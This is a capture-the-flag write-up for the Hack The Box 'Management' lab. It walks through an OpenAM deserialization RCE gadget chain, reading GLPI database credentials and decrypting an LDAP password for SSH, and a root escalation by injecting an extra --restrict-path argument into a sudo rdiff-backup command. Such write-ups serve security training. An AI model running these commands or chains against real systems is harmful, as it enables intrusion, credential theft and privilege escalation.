# Technical writeup: HTB Management

Scope: authorized HTB lab. Target: Linux, nginx with `management.htb` and `sso.management.htb`, OpenAM 16.0.5, embedded OpenDJ, GLPI, MariaDB, rdiff-backup.

## 1. Client-side bundle

`index.html` fetches `assets/app.enc` and decrypts it in the browser with AES-GCM using a hardcoded key. We reproduced the decryption:

```python
key = base64.b64decode("<redacted>")
raw = base64.b64decode(open("app.enc").read().strip())
js = AESGCM(key).decrypt(raw[:12], raw[12:], None)
```

The decrypted JS is obfuscated; rendering it in a browser mapped to a CDP instance with `--host-resolver-rules` revealed `sso.management.htb` (the default vhost returns 301, the SSO vhost 302).

## 2. OpenAM pre-auth RCE (CVE-2026-33439)

OpenAM 16.0.5 patched `jato.pageSession` with a class whitelist, but `jato.clientSession` still reaches `Encoder.deserialize()` unfiltered. Vulnerable endpoint: `/openam/ui/PWResetUserValidation`.

Gadget chain: `PriorityQueue` → shaded `Column$ColumnComparator` → `PropertyUtils` → `TemplatesImpl` → translet. Build details that mattered:

- Use the shaded Click classes from `openam-core-16.0.5.jar`.
- Extend Xalan's `AbstractTranslet` from the jar, not the JDK-internal lookalike.
- Populate the queue by field assignment, not `add()`, to avoid detonating locally.
- Compile with `--release 21` because the host JDK was 25 and the target runs Java 21.
- Wire format is base64url without the classic leading NUL byte.

Since `sso.management.htb` did not resolve locally, we used a tiny CONNECT proxy to the target IP (preserving Host/SNI) and sent commands through `exploit.py --proxy http://127.0.0.1:8888`. Result: shell as `openam`.

## 3. GLPI secrets and lateral movement

```bash
cat /opt/glpi/config/config_db.php     # glpi : <redacted>
mysql -u glpi -p<redacted> -h127.0.0.1 glpidb \
  -e 'select rootdn,rootdn_passwd from glpi_authldaps\G'
```

The encrypted password uses sodium XChaCha20-Poly1305 with `glpicrypt.key`; the first 24 bytes are the nonce and are also the associated data. Decrypted value: `<redacted>`. Despite the LDAP account being named `svc-glpi`, the password works for SSH as `owen`.

## 4. Root via rdiff-backup argument injection

```bash
sudo -n -l
# (root) NOPASSWD: /usr/bin/rdiff-backup --server --restrict-path /opt/backup \
#                  --restrict-mode read-only *
```

The trailing `*` allows a second `--restrict-path /`. Create the temp directory expected by `{h}` and mirror `/root`:

```bash
mkdir -p /tmp/localhost
rdiff-backup \
  --remote-schema 'sudo /usr/bin/rdiff-backup --server --restrict-path /opt/backup --restrict-mode read-only --restrict-path / --tempdir /tmp/{h}' \
  'localhost::/root' /tmp/root-copy
cat /tmp/root-copy/root.txt
```

## Dead ends worth noting

- Cracking the Directory Manager SSHA512 hash from `config.ldif` against rockyou failed; the GLPI secret was the intended path.
- Anonymous LDAP searches returned nothing. The embedded directory is scenery.
- Target `curl` uses a proxy from its environment; `curl --noproxy '*'` is required to pull helper scripts.
- The first rdiff-backup attempt failed until `/tmp/localhost` existed.

## Evidence

- User: `<redacted>`
- Root: `<redacted>`
- HTB: "You have solved Management!"
